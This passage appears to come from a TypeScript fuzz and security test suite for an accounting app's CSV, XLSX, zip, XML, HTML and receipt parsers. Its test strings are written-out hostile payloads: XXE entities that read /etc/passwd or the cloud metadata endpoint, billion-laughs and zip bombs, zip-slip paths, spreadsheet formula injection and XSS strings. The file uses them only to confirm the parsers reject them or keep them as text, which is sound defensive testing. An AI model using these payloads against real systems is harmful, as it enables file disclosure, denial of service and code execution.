	'(', ')', '(1', '-', '1', '٣', '.', ',00', ' ', '=', '+', '@', 'AED', 'Total', 'VAT', 'TRN', 'bank', 'Date: 2026-01-01', '<row>', '</row>', '<row r="1">', '<c r="A1">',
	'<c r="XFD1" t="inlineStr">', '<c r="ZZZZZZZZ1">', '<c t="s">', '<v>', '</v>', '<v>99999999999</v>', '<t>', '</t>', '<si>', '</si>', '<tr>', '</tr>', '<td>', '</td>', '<th x="',
	'<br>', '<![CDATA[', ']]>', '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>', '<x:row>', '<is>'];

/** Structure-aware damage: the format's own tokens, deletions, truncation, duplicated runs, floods of one token
 * (huge fields, deep nesting, unclosed tags), stray code units (lone surrogates, NUL) and mixed line endings. */
function mutate(r: Rng, s: string): string {
	for (let k = 1 + r(4); k > 0; k--) {
		const i = r(s.length + 1);
		const j = i + r(Math.min(64, s.length - i) + 1);
		const tok = TOKENS[r(TOKENS.length)]!;
		const put = (x: string, end = i) => s.slice(0, i) + x + s.slice(end);
		const op = r(7);
		if (op === 0) s = put(tok);
		else if (op === 1) s = put('', j);
		else if (op === 2) s = s.slice(0, i);
		else if (op === 3) s = put(s.slice(i, j).repeat(2 + r(30)));
		else if (op === 4) s = put(tok.repeat(500 + r(8000)));
		else if (op === 5) s = put(String.fromCharCode(r(0x10000)), Math.min(i + 1, s.length));
		else s = s.replace(/\r?\n/g, () => ['\n', '\r', '\r\n', '\n\r'][r(4)]!);
	}
	return s;
}

const cat = (parts: Uint8Array[]) => {
	const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
	let o = 0;
	for (const p of parts) {
		out.set(p, o);
		o += p.length;
	}
	return out;
};
const le = (n: number, bytes: number) => Uint8Array.from({ length: bytes }, (_, i) => Math.floor(n / 256 ** i) % 256);
const deflate = async (data: Uint8Array | string) =>
	new Uint8Array(await new Response(new Blob([data]).stream().pipeThrough(new CompressionStream('deflate-raw'))).arrayBuffer());

/** One zip entry; `size` overrides both declared sizes, `at` points the directory at another entry's bytes. */
type Entry = { name: string; data?: Uint8Array | string; method?: number; flags?: number; attrs?: number; size?: number; at?: number };
function zipOf(entries: Entry[], count = entries.length): Uint8Array {
	const enc = new TextEncoder();
	const [local, dir] = [[] as Uint8Array[], [] as Uint8Array[]];
	let at = 0;
	for (const e of entries) {
		const name = enc.encode(e.name);
		const data = typeof e.data === 'string' ? enc.encode(e.data) : (e.data ?? new Uint8Array());
		const size = e.size ?? data.length;
		const head = [le(e.flags ?? 0, 2), le(e.method ?? 0, 2), le(0, 8), le(size, 4), le(size, 4), le(name.length, 2)];
		dir.push(le(0x02014b50, 4), le(20, 2), le(20, 2), ...head, le(0, 8), le(e.attrs ?? 0, 4), le(e.at ?? at, 4), name);
		if (e.at !== undefined) continue;
		const l = cat([le(0x04034b50, 4), le(20, 2), ...head, le(0, 2), name, data]);
		local.push(l);
		at += l.length;
	}
	const d = cat(dir);
	return cat([...local, d, le(0x06054b50, 4), le(0, 4), le(count, 2), le(count, 2), le(d.length, 4), le(at, 4), le(0, 2)]);
}
const ab = (b: Uint8Array) => b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer;

/** Zip header fields (offset from each signature, width) set to extremes, bit flips and truncation. */
const ZIP_FIELDS: [number, [number, number][]][] = [
	[0x02014b50, [[8, 2], [10, 2], [20, 4], [24, 4], [28, 2], [30, 2], [32, 2], [42, 4]]],
	[0x04034b50, [[6, 2], [18, 4], [26, 2], [28, 2]]],
	[0x06054b50, [[10, 2], [12, 4], [16, 4]]]
];
const EXTREMES = [0, 1, 8, 99, 0x7f, 0xff, 0x7fff, 0xffff, 0x7fffffff, 0xffffffff];
function mutateZip(r: Rng, src: Uint8Array): Uint8Array {
	let b = src.slice();
	for (let k = 1 + r(3); k > 0; k--) {
		const v = new DataView(b.buffer);
		const op = r(5);
		if (op < 3) {
			const [sig, fields] = ZIP_FIELDS[r(ZIP_FIELDS.length)]!;
			const offs = [...b.keys()].filter((i) => i + 4 <= b.length && v.getUint32(i, true) === sig);
			const [off, width] = fields[r(fields.length)]!;
			const p = (offs[r(offs.length)] ?? 0) + off;
			const x = r(2) ? EXTREMES[r(EXTREMES.length)]! : r(0x10000);
			if (p + width > b.length) continue;
			if (width === 2) v.setUint16(p, x & 0xffff, true);
			else v.setUint32(p, x >>> 0, true);
		} else if (op === 3 && b.length) b[r(b.length)] ^= 1 << r(8);
		else b = b.slice(0, r(b.length + 1));
	}
	return b;
}

const cellCount = (c: { headers: string[]; rows: { cells: string[] }[] }) => c.headers.length + c.rows.reduce((n, x) => n + x.cells.length, 0);
const cellChars = (c: { headers: string[]; rows: { cells: string[] }[] }) => [c.headers, ...c.rows.map((x) => x.cells)].flat().reduce((n, x) => n + x.length, 0);

test('fuzz_safe_url: only http(s), mailto, tel and paths on this site reach an href', () => {
	for (const ok of ['https://pay.stripe.com/x', 'http://localhost:5173/a', 'HTTPS://EXAMPLE.AE/', 'mailto:a@b.ae', 'tel:+97141234567', '/c/1/invoices/2', '?tab=x', '#top', 'relative/path'])
		assert.equal(safeUrl(ok), ok, ok);
	const bad = [
		'javascript:alert(1)', 'JaVaScRiPt:alert(1)', ' \t\n javascript:alert(1)', '\0javascript:alert(1)', '\x01\x1f javascript:alert(1)', 'java\tscript:alert(1)',
		'java\nscript:alert(1)', 'java\rscript:alert(1)', 'javascript\t:alert(1)', 'javascript://%0aalert(1)', 'vbscript:msgbox(1)', 'VBSCRIPT:x',
		'data:text/html,<script>alert(1)</script>', 'data:image/svg+xml,<svg onload=alert(1)>', ' data:text/html;base64,PHNjcmlwdD4=', 'blob:https://app.test/0c1d',
		'file:///etc/passwd', 'about:blank', 'ftp://x.test/', 'ws://x.test/', 'jar:x', 'otpauth://totp/x', '', null, undefined
	];
	for (const b of bad) assert.equal(safeUrl(b), undefined, JSON.stringify(b));
	// Entity-like spellings are not decoded by an attribute binding, so they stay harmless paths on this site.
	for (const p of ['javascript&colon;alert(1)', 'javascript&#58;alert(1)', 'jav&#x09;ascript:alert(1)', 'javascript%3aalert(1)', '\u00a0javascript:alert(1)'])
		assert.equal(new URL(safeUrl(p)!, 'https://app.test/c/1/').origin, 'https://app.test', p);
	const r = xorshift(7);
	const pieces = ['', ' ', '\t', '\n', '\r', '\0', '\x1f', '\u00a0', '\uFEFF', '/', '\\', '%', '&#', ':', '%3a', 'java', 'script', 'vb', 'data', 'blob', 'http', 's', 'mailto', 'tel', 'file'];
	const n = rounds(5000);
	for (let i = 0; i < n; i++) {
		let s = '';
		for (let k = r(8); k >= 0; k--) {
			const p = pieces[r(pieces.length)]!;
			s += r(2) ? p.toUpperCase() : p;
		}
		s += r(2) ? ':alert(1)' : '//x.test/';
		const out = safeUrl(s);
		if (out !== undefined) assert.ok(['http:', 'https:', 'mailto:', 'tel:'].includes(new URL(out, 'https://app.test/').protocol), JSON.stringify(s));
	}
});

test('fuzz_csv_parser', async (t) => {
	const seeds = [
		'Name,Email,TRN\nAli Trading LLC,ali@example.ae,100111222333003\n"Quote ""inside""","multi\nline",\n',
		'Date;Vendor;Amount\n01/02/2026;Café;1.234,56\n02/02/2026;"A;B";(12.50)\n',
		'\uFEFFa\tb\tc\r\n1\t2\t3\r\n'
	];
	const r = xorshift(1);
	const n = rounds(2000);
	const t0 = performance.now();
	for (let i = 0; i < n; i++) {
		const s = mutate(r, seeds[i % seeds.length]!);
		const csv = await timed(`parseCsv #${i}`, () => parseCsv(s));
		assert.ok(cellCount(csv) <= 2 * s.length + 2 && cellChars(csv) <= s.length, `parseCsv #${i}: output bounded`);
	}
	t.diagnostic(`parseCsv: ${n} inputs in ${Math.round(performance.now() - t0)} ms`);

	await t.test('formula_prefixes_stay_text', () => {
		const csv = parseCsv('name,amount\n=1+2,+3\n-4,@SUM(A1)\n"\t=cmd|\' /C calc\'!A0","\r=HYPERLINK(""http://x"")"\n');
		assert.deepEqual(csv.rows.map((x) => x.cells), [['=1+2', '+3'], ['-4', '@SUM(A1)'], ["\t=cmd|' /C calc'!A0", '\r=HYPERLINK("http://x")']]);
	});
	await t.test('mixed_delimiters', () => {
		assert.deepEqual(parseCsv('a;b;c,d\n1;2;3,4').headers, ['a', 'b', 'c,d'], 'the first line picks the delimiter');
		assert.deepEqual(parseCsv('a,b\tc;d\n1').headers, ['a', 'b\tc;d']);
	});
	await t.test('unterminated_quote_swallows_the_rest_without_hanging', () => {
		const csv = parseCsv('a,b\n"open,' + 'x,y\n'.repeat(200_000));
		assert.equal(csv.rows.length, 1);
		assert.equal(csv.rows[0]!.cells.length, 1);
	});
	await t.test('one_megabyte_lines', async () => {
		assert.equal((await timed('1 MB cell', () => parseCsv('x'.repeat(1 << 20)))).headers[0]!.length, 1 << 20);
		assert.equal((await timed('1 MB of commas', () => parseCsv('a,'.repeat(1 << 19)))).headers.length, (1 << 19) + 1);
		assert.equal((await timed('1 MB quoted', () => parseCsv('"' + '""'.repeat(1 << 19) + '"\n1'))).headers[0]!.length, 1 << 19);
	});
	await t.test('bom_variants', () => {
		assert.deepEqual(parseCsv('\uFEFFa,b\n1,2').headers, ['a', 'b'], 'UTF-8 BOM dropped');
		// UTF-16 files are not decoded (no import offers them); they must still read as harmless text.
		for (const bytes of [[0xff, 0xfe, 0x61, 0, 0x2c, 0, 0x62, 0], [0xfe, 0xff, 0, 0x61, 0, 0x2c, 0, 0x62], [0xef, 0xbb, 0xbf, 0x61, 0x2c, 0x62]]) {
			const text = decode(new Uint8Array(bytes), 'windows-1252');
			assert.ok(cellChars(parseCsv(text)) <= text.length);
		}
	});
});

test('fuzz_import_values', async (t) => {
	const cells = ['Credit Note', 'TRUE', 'Debit Note', '1.2E+4', '3.2E-', '1e-999999', '١٫٢E+٤', '1,234.56', '(12.50)', 'AED -5', '5-', '٣٤٥', '2026-02-29', '31/12/2026', '45672', 'Dubai', 'AE', '', '=1+1', '1.234,56'];
	const r = xorshift(2);
	const n = rounds(1000);
	const t0 = performance.now();
	const presets = Object.keys(SETTLEMENT_PRESETS);
	for (let i = 0; i < n; i++) {
		const row = Array.from({ length: 1 + r(8) }, () => mutate(r, cells[r(cells.length)]!));
		const map = Object.fromEntries(['name', 'legal_name', 'country', 'region', 'city', 'net', 'vat', 'total', 'date', 'credit_note', 'basic', 'deductions', 'start', 'leave_days', 'iban'].map((f) => [f, r(row.length + 1) - 1]));
		await timed(`values #${i}`, () => {
			for (const c of row) {
				const d = normDecimal(c);
				assert.ok(d === null || /^-?\d+\.\d{2}$/.test(d), `normDecimal(${JSON.stringify(c.slice(0, 40))}) = ${d}`);
				normDate(c, 'DMY');
				excelDate(c);
				emirateCode(c);
			}
			mapCustomer(row, map);
			mapExpense(row, map, 'MDY');
			mapPayroll(row, map, 'YMD');
			const preset = presets[r(presets.length)]!;
			const csv = { headers: row, rows: [row, row].map((cells, line) => ({ line, cells })) };
			mapSettlement(csv, settlementMapping(row, preset), preset);
		});
	}
	t.diagnostic(`import values: ${n} rows in ${Math.round(performance.now() - t0)} ms`);
	await t.test('bracket_flood_is_linear', async () => {
		// Was /\(.*\d.*\)/: 5.5 s for 5,000 characters, cubic.
		assert.equal(await timed('(1 x 50k', () => normDecimal('(1'.repeat(50_000))), null, 'unclosed parentheses');
		assert.equal(normDecimal('(12.50)'), '-12.50');
		assert.equal(normDecimal('()5'), null);
		assert.equal(normDecimal('(a)(1)'), null);
	});
	await t.test('time_part_strip_is_linear', async () => {
		// Was /[T ].*$/: a newline after many spaces made it retry from each one (0.6 s for 40,000 characters).
		assert.equal(await timed('spaces then newline', () => normDate('a '.repeat(200_000) + '\nx', 'DMY')), null);
		assert.equal(normDate('31/01/2026 10:00', 'DMY'), '2026-01-31');
		assert.equal(normDate('2026-01-31T10:00:00Z', 'YMD'), '2026-01-31');
	});
});

const SHARED = '<sst><si><t>Name</t></si><si><r><t>Basic </t></r><r><t>Salary</t></r></si><si><t>Ali &amp; Co</t></si></sst>';
const SHEET =
	'<worksheet><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>' +
	'<row r="2"><c r="A2" t="s"><v>2</v></c><c r="C2"><v>8000</v></c></row>' +
	'<row r="3"><c r="A3" t="inlineStr"><is><t>Sara</t></is></c><c r="B3"><v>4000.5</v></c></row><row r="4"/></sheetData></worksheet>';
const xlsx = (sheet = SHEET, shared = SHARED) =>
	zipOf([{ name: '[Content_Types].xml', data: '<Types/>' }, { name: 'xl/sharedStrings.xml', data: shared }, { name: 'xl/worksheets/sheet1.xml', data: sheet }]);
const readSheet = (sheet: string, shared = SHARED) => readXlsx(ab(xlsx(sheet, shared)));
const inline = (text: string, attrs = '') => `<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr"${attrs}><is><t>${text}</t></is></c></row><row r="2"><c r="A2"><v>1</v></c></row></sheetData></worksheet>`;

test('fuzz_xlsx_reader', async (t) => {
	assert.deepEqual((await readSheet(SHEET)).rows.map((x) => x.cells), [['Ali & Co', '', '8000'], ['Sara', '4000.5']], 'the seed reads');
	const r = xorshift(3);
	const n = rounds(300);
	let t0 = performance.now();
	for (let i = 0; i < n; i++) {
		const [sheet, shared] = r(3) ? [mutate(r, SHEET), SHARED] : [SHEET, mutate(r, SHARED)];
		const out = await settle(`xml #${i}`, () => readSheet(sheet, shared));
		if (out) assert.ok(cellCount(out) <= sheet.length + shared.length + 16384, `xml #${i}: bounded`);
	}
	t.diagnostic(`readXlsx, damaged XML: ${n} files in ${Math.round(performance.now() - t0)} ms`);
	const parts: Entry[] = [
		{ name: 'xl/sharedStrings.xml', data: await deflate(SHARED), method: 8 },
		{ name: 'xl/worksheets/sheet1.xml', data: await deflate(SHEET), method: 8 }
	];
	const seeds = [zipOf(parts), xlsx()];
	t0 = performance.now();
	for (let i = 0; i < n; i++) {
		const buf = mutateZip(r, seeds[i % 2]!);
		const out = await settle(`zip #${i}`, () => readXlsx(ab(buf)));
		if (out) assert.ok(cellCount(out) <= 1100 * buf.length + 16384, `zip #${i}: bounded`);
	}
	t.diagnostic(`readXlsx, damaged zip: ${n} files in ${Math.round(performance.now() - t0)} ms`);
});

test('fuzz_zip_archive_tricks', async (t) => {
	const sheet = inline('Name');
	const rejects = (entries: Entry[], message: string, count?: number) => assert.rejects(readXlsx(ab(zipOf(entries, count))), { message });
	await t.test('zip_slip_names_are_only_map_keys', async () => {
		const names = ['../../x.csv', '/etc/x.csv', 'C:\\Windows\\x.csv', '..\\..\\x.csv', 'a\0b.csv', 'x/../../../y.csv'];
		const zip = zipOf(names.map((name) => ({ name, data: 'Name,Email\nAli,ali@example.ae' })));
		assert.deepEqual([...(await unzip(ab(zip), () => true)).keys()], names, 'kept as data: nothing is written anywhere');
		const tables = await readFile('export.zip', ab(zip), 'other');
		assert.deepEqual(tables.map((x) => x.name), ['x.csv', 'x.csv', 'C:\\Windows\\x.csv', '..\\..\\x.csv', 'a\0b.csv', 'y.csv'], 'shown by their last part');
		await rejects([{ name: '../xl/worksheets/sheet1.xml', data: sheet }, { name: '/xl/worksheets/sheet1.xml', data: sheet }], 'no worksheet');
	});
	await t.test('nul_bytes_in_names', () => rejects([{ name: 'xl/worksheets/sheet1.xml\0.txt', data: sheet }, { name: 'xl/worksheets/sheet1\0.xml', data: sheet }], 'no worksheet'));
	await t.test('symlink_entry_is_not_followed', async () => {
		const out = await readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data: '/etc/passwd', attrs: 0xa1ff0000 }])));
		assert.deepEqual(out, { headers: [], rows: [] }, 'the link target is only text');
	});
	await t.test('duplicate_names_last_wins', async () => {
		const out = await readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data: inline('First') }, { name: 'xl/worksheets/sheet1.xml', data: inline('Second') }])));
		assert.deepEqual(out.headers, ['Second']);
	});
	await t.test('huge_declared_size', async () => {
		await settle('stored, size 4 GB', () => readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data: sheet, size: 0xffffffff }]))));
		await settle('deflated, size 4 GB', async () => readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data: await deflate(sheet), method: 8, size: 0xffffffff }]))));
	});
	await t.test('declared_size_differs_from_content', async () => {
		const data = await deflate(sheet);
		await assert.rejects(readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data, method: 8, size: data.length - 5 }]))), (e) => isClean(e), 'a cut deflate stream');
		await settle('size past the entry', () => readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data, method: 8, size: data.length + 40 }]))));
	});
	await t.test('nested_zip_is_not_opened', async () => {
		const inner: Entry[] = [{ name: 'xl/worksheets/sheet1.xml', data: await deflate(SHEET), method: 8 }];
		const out = await readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', data: zipOf(inner) }])));
		assert.deepEqual(out, { headers: [], rows: [] }, 'an archive inside is only bytes');
	});
	await t.test('zip_bomb_one_entry', async () => {
		let mb = 80; // 80 MB of zeros, 80 KB deflated: past the 64 MB cap
		// Inflating up to the cap is real work (Node's web streams are slow); the point is that it stops.
		const zeros = new ReadableStream<Uint8Array>({ pull: (c) => (mb-- > 0 ? c.enqueue(new Uint8Array(1 << 20)) : c.close()) });
		const data = new Uint8Array(await new Response(zeros.pipeThrough(new CompressionStream('deflate-raw'))).arrayBuffer());
		await timed('bomb', () => rejects([{ name: 'xl/worksheets/sheet1.xml', data, method: 8 }], 'zip too large'), 20_000);
	});
	await t.test('zip_bomb_overlapping_entries', async () => {
		const data = await deflate(new Uint8Array(8 << 20));
		const entries: Entry[] = [{ name: 'xl/p0.xml', data, method: 8 }, ...Array.from({ length: 30 }, (_, i): Entry => ({ name: `xl/p${i + 1}.xml`, method: 8, size: data.length, at: 0 }))];
		await timed('overlap', () => rejects(entries, 'zip too large'), 20_000);
		const stored: Entry[] = [{ name: 'xl/a.xml', data: 'x'.repeat(1 << 20) }, ...Array.from({ length: 100 }, (_, i): Entry => ({ name: `xl/b${i}.xml`, size: 1 << 20, at: 0 }))];
		await timed('stored overlap', () => rejects(stored, 'zip too large'), 20_000);
	});
	await t.test('encrypted_entries_are_skipped', () => rejects([{ name: 'xl/worksheets/sheet1.xml', data: sheet, flags: 1 }], 'no worksheet'));
	await t.test('unknown_methods_are_skipped', () => rejects([{ name: 'xl/worksheets/sheet1.xml', data: sheet, method: 99 }], 'no worksheet'));
	await t.test('counts_and_offsets_out_of_range', async () => {
		await rejects([{ name: 'xl/worksheets/sheet1.xml', data: sheet }], 'bad zip directory', 0xffff);
		await settle('local header past the end', () => readXlsx(ab(zipOf([{ name: 'xl/worksheets/sheet1.xml', at: 0x7fffffff }]))));
		await assert.rejects(readXlsx(new ArrayBuffer(0)), { message: 'not a zip file' });
	});
});

test('fuzz_xml_attacks', async (t) => {
	const cell = async (sheet: string, shared = SHARED) => (await timed('xml', () => readSheet(sheet, shared))).headers[0];
	await t.test('xxe_entities_are_never_expanded', async () => {
		for (const decl of ['<!ENTITY xxe SYSTEM "file:///etc/passwd">', '<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">', '<!ENTITY xxe PUBLIC "x" "https://evil.example/x">']) {
			const shared = `<?xml version="1.0"?><!DOCTYPE sst [${decl}]><sst><si><t>&xxe;</t></si></sst>`;
			assert.equal(await cell(`<!DOCTYPE w [${decl}]>` + inline('&xxe;')), '&xxe;');
			assert.equal(await cell('<worksheet><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row></sheetData></worksheet>', shared), '&xxe;');
		}
	});
	await t.test('billion_laughs', async () => {
		const lol = Array.from({ length: 9 }, (_, i) => `<!ENTITY lol${i + 1} "${`&lol${i};`.repeat(10)}">`).join('');
		assert.equal(await cell(`<!DOCTYPE l [<!ENTITY lol0 "lol">${lol}]>` + inline('&lol9;')), '&lol9;');
	});
	await t.test('quadratic_blowup', async () => {
		const out = await cell(`<!DOCTYPE q [<!ENTITY a "${'a'.repeat(50_000)}">]>` + inline('&a;'.repeat(20_000)));
		assert.equal(out, '&a;'.repeat(20_000));
	});
	await t.test('parameter_entities', async () => {
		assert.equal(await cell('<!DOCTYPE p [<!ENTITY % ext SYSTEM "http://evil.example/x.dtd"> %ext;]>' + inline('%ext;&ext;')), '%ext;&ext;');
	});
	await t.test('deep_nesting', async () => {
		assert.equal(await cell(`<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr">${'<is>'.repeat(100_000)}<t>deep</t>${'</is>'.repeat(100_000)}</c></row></sheetData></worksheet>`), 'deep');
		assert.equal(await cell(`<worksheet>${'<sheetData>'.repeat(100_000)}<row><c t="inlineStr"><is><t>x</t></is></c></row></worksheet>`), 'x');
	});
	await t.test('huge_attribute_values', async () => {
		assert.equal(await cell(inline('big', ` junk="${'a'.repeat(2_000_000)}"`)), 'big');
		await settle('unterminated attribute', () => readSheet(`<worksheet><sheetData><row r="1"><c r="${'A'.repeat(1_000_000)}`));
	});
	await t.test('cdata_tricks', async () => {
		await settle('cdata', () => readSheet(inline('<![CDATA[</t></is></c></row><row><c t="inlineStr"><is><t>evil]]>')));
		await settle('cdata in shared', () => readSheet(SHEET, '<sst><si><t><![CDATA[<si><t>x</t></si>]]></t></si></sst>'));
	});
	await t.test('namespace_confusion', async () => {
		const sheet = '<x:worksheet xmlns:x="urn:x"><x:sheetData><x:row r="1"><x:c t="inlineStr"><x:is><x:t>prefixed</x:t></x:is></x:c></x:row>' + '<row xmlns="urn:evil" r="2"><c t="inlineStr"><is><t>plain</t></is></c></row></x:sheetData></x:worksheet>';
		assert.equal(await cell(sheet), 'plain', 'prefixed elements are not read');
	});
	await t.test('unclosed_tag_floods_are_linear', async () => {
		// The lazy regexes this replaced took minutes on these (each open tag rescanned to the end).
		for (const flood of ['<row>', '<row ', '<c>', '<c ', '<c t="inlineStr"><is><t>', '<t>', '<v>', '<si>']) {
			const f = flood.repeat(100_000);
			await settle(flood, () => readSheet(`<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr">${f}</c>${f}</row>${f}</sheetData></worksheet>`, `<sst>${f}</sst>`));
		}
	});
	await t.test('character_references_out_of_range', async () => {
		assert.equal(await cell(inline('&#99999999;&#x110000;&#xFFFFFFFFFFFF;&#abc;&#65;&#x1F600;&amp;lt;')), '\uFFFD\uFFFD\uFFFD\uFFFDA\u{1F600}&lt;');
		assert.equal(xmlText('&#1114111;&#1114112;'), '\u{10FFFF}\uFFFD');
		// Surrogates are no characters: a lone one would make the import's JSON unreadable to the server.
		assert.equal(xmlText('&#xD800;&#56319;&#xDC00;&#xDFFF;&#xD7FF;&#xE000;'), '\uFFFD\uFFFD\uFFFD\uFFFD\uD7FF\uE000');
	});
	await t.test('far_right_columns', async () => {
		assert.deepEqual((await readSheet('<worksheet><sheetData><row r="1"><c r="A1"><v>1</v></c><c r="ZZZZZZZZZZ1"><v>2</v></c></row></sheetData></worksheet>')).headers, ['1'], 'past XFD: dropped');
		const flood = '<row><c r="XFD1"><v>1</v></c></row>'.repeat(2000);
		await assert.rejects(readSheet(`<worksheet><sheetData>${flood}</sheetData></worksheet>`), { message: 'sheet too large' }, '33 million padding cells refused');
	});
	await t.test('elements_scanner', () => {
		assert.deepEqual([...elements('<a x="1">one</a><a/><A>two</A ><ab>no</ab><a>open', 'a')], [[' x="1"', 'one'], ['', ''], ['', 'two']]);
	});
});

test('fuzz_html_table_reader', async (t) => {
	const seed = readFileSync(new URL('bitrix24/deals.xls', crmFixtures), 'utf8');
	const base = readHtmlTable(seed);
	assert.ok(base.rows.length > 0, 'the seed reads');
	const r = xorshift(4);
	const n = rounds(1500);
	const t0 = performance.now();
	for (let i = 0; i < n; i++) {
		const s = mutate(r, seed);
		const out = await timed(`html #${i}`, () => readHtmlTable(s));
		assert.ok(cellCount(out) <= s.length && cellChars(out) <= s.length, `html #${i}: bounded`);
	}
	t.diagnostic(`readHtmlTable: ${n} files in ${Math.round(performance.now() - t0)} ms`);
	await t.test('unclosed_floods_are_linear', async () => {
		for (const s of ['<tr>'.repeat(200_000), '<tr '.repeat(200_000), `<tr>${'<td>'.repeat(200_000)}</tr>`, `<tr><td>${'<'.repeat(1_000_000)}</td></tr>`, `<tr><td>${'<br'.repeat(300_000)}</td></tr>`])
			await timed(s.slice(0, 12), () => readHtmlTable(s));
	});
	await t.test('character_references_out_of_range', () => {
		assert.deepEqual(readHtmlTable('<table><tr><th>&#99999999;</th><th>&#abc;</th><th>a&nbsp;b</th></tr><tr><td>1</td></tr></table>').headers, ['\uFFFD', '\uFFFD', 'a b']);
	});
	await t.test('markup_stays_text', () => {
		const out = readHtmlTable('<table><tr><th>A</th></tr><tr><td><img src=x onerror=alert(1)>&lt;script&gt;alert(1)&lt;/script&gt;</td></tr></table>');
		assert.equal(out.rows[0]!.cells[0], '<script>alert(1)</script>', 'decoded to text, which the UI escapes; tags themselves are dropped');
	});
});

test('fuzz_crm_read_file', async (t) => {
	const csv = readFileSync(new URL('hubspot/hubspot-crm-exports-all-contacts-2026-12-11.csv', crmFixtures), 'utf8');
	const html = readFileSync(new URL('bitrix24/deals.xls', crmFixtures), 'utf8');
	const zip = new Uint8Array(readFileSync(new URL('salesforce-export.zip', crmFixtures)));
	const enc = new TextEncoder();
	const r = xorshift(5);
	const n = rounds(600);
	const t0 = performance.now();
	for (let i = 0; i < n; i++) {
		const source = CRM_SOURCES[r(CRM_SOURCES.length)]!;
		const kind = r(4);
		let bytes: Uint8Array;
		if (kind === 3) bytes = mutateZip(r, zip);
		else {
			bytes = enc.encode(mutate(r, kind === 0 ? csv : html));
			// Invalid UTF-8: overlongs, lone continuation bytes, encoded surrogates, a cut multi-byte sequence.
			for (let k = r(4); k > 0; k--) {
				const at = r(bytes.length + 1);
				bytes = cat([bytes.subarray(0, at), Uint8Array.from([[0xc0, 0xaf], [0x80], [0xed, 0xa0, 0x80], [0xf0, 0x9f], [0xff, 0xfe]][r(5)]!), bytes.subarray(at)]);
			}
		}
		const name = ['contacts.csv', 'deals.xls', 'x.csv', 'export.zip'][kind]!;
		const out = await settle(`${source} ${name} #${i}`, () => readFile(name, ab(bytes), source));
		if (kind < 3) assert.ok(out, `${name} #${i}: text files never fail`);
		for (const x of out ?? []) assert.ok(cellCount(x.csv) <= 2 * 1100 * bytes.length + 2, `${name} #${i}: bounded`);
	}
	t.diagnostic(`readFile: ${n} files in ${Math.round(performance.now() - t0)} ms`);
});

test('fuzz_receipt_parser', async (t) => {
	const seeds = [
		'DUBAI ELECTRICITY & WATER\nTAX INVOICE No. DEWA-2026-10-555\nTRN 100111222333003\nDate: 2026-10-05\nNet amount AED 1,000.00\nVAT 5% AED 50.00\nTotal AED 1,050.00',
		'SHAKE SHACK DUBAI MALL\nTRN: 100 2345 6789 0003\nReceipt #: 4471\nDate: 12/11/2026 19:42\n2 x ShackBurger 70.00\nSubtotal 83.81\nVAT 5% 4.19\nTotal AED 88.00',
		'مطعم\nالرقم الضريبي ١٠٠١١١٢٢٢٣٣٣٠٠٣\nالتاريخ ٠٥/١٠/٢٠٢٦\nالإجمالي ١٠٥٫٠٠ درهم'
	];
	const r = xorshift(6);
	const n = rounds(1500);
	const t0 = performance.now();
	const junk = [null, 0, -1, 1e308, NaN, '', ' ', '1,000.00', '-5', '99999999999999999999.99', 'AED', '2026-02-30', '100111222333003', 'x'.repeat(10_000), ['a'], { a: 1 }, true, 'standard', 'entertainment'];
	for (let i = 0; i < n; i++) {
		const text = mutate(r, seeds[i % seeds.length]!);
		const raw = await timed(`receipt #${i}`, () => parseReceiptText(text, TODAY));
		assert.ok(JSON.stringify(raw).length < 4000, `receipt #${i}: bounded`);
		toSuggestion(raw);
		// What a model returns (Gemini Nano, cloud AI) is untrusted JSON of any shape.
		const model = Object.fromEntries(['supplier_name', 'supplier_trn', 'supplier_country', 'document_number', 'date', 'description', 'currency', 'net_amount', 'vat_amount', 'total_amount', 'treatment', 'category', 'confidence'].map((k) => [k, junk[r(junk.length)]]));
		const merged = merge(raw, model as Partial<typeof raw>);
		assert.ok(JSON.stringify(merged).length < 4000, `merge #${i}: bounded`);
		for (const v of Object.values(toSuggestion(merged).suggestion)) assert.equal(typeof v, 'string');
	}
	t.diagnostic(`parseReceiptText + merge: ${n} texts in ${Math.round(performance.now() - t0)} ms`);
	await t.test('long_lines_are_capped', async () => {
		for (const line of ['1'.repeat(100_000), 'bank '.repeat(20_000), '1,'.repeat(50_000), '1 jan'.repeat(20_000)])
			await timed(line.slice(0, 8), () => parseReceiptText(`${line}\n`.repeat(5), TODAY));
	});
});

import { fold as foldSearch, search } from './quicksearch.ts';
import { isEdit, lightDismiss } from './dismiss.ts';

test('quick search: labels then English keywords, prefixes first, no case, accents or Arabic letter forms', () => {
	const items = [
		{ label: 'Factures récurrentes', en: 'Recurring invoices Sales' },
		{ label: 'Factures', en: 'Invoices Sales' },
		{ label: 'Nouvelle facture', en: 'New invoice' },
		{ label: 'فاتورة جديدة', en: 'New invoice' },
		{ label: 'إعدادات الشركة', en: 'Company Settings' }
	];
	const labels = (q: string) => search(items, q).map((i) => i.label);
	assert.deepEqual(labels('FACT'), ['Factures récurrentes', 'Factures', 'Nouvelle facture'], 'the label starting with it, then a word of it');
	assert.deepEqual(labels('recurr'), ['Factures récurrentes'], 'accents and case do not matter');
	assert.deepEqual(labels('invoice'), ['Factures', 'Factures récurrentes', 'Nouvelle facture', 'فاتورة جديدة'], 'English keywords: prefix first');
	assert.deepEqual(labels('new inv'), ['Nouvelle facture', 'فاتورة جديدة']);
	assert.deepEqual(labels('invoice new'), ['Nouvelle facture', 'فاتورة جديدة'], 'every word, in any order');
	assert.deepEqual(labels('فاتوره'), ['فاتورة جديدة'], 'ة typed as ه');
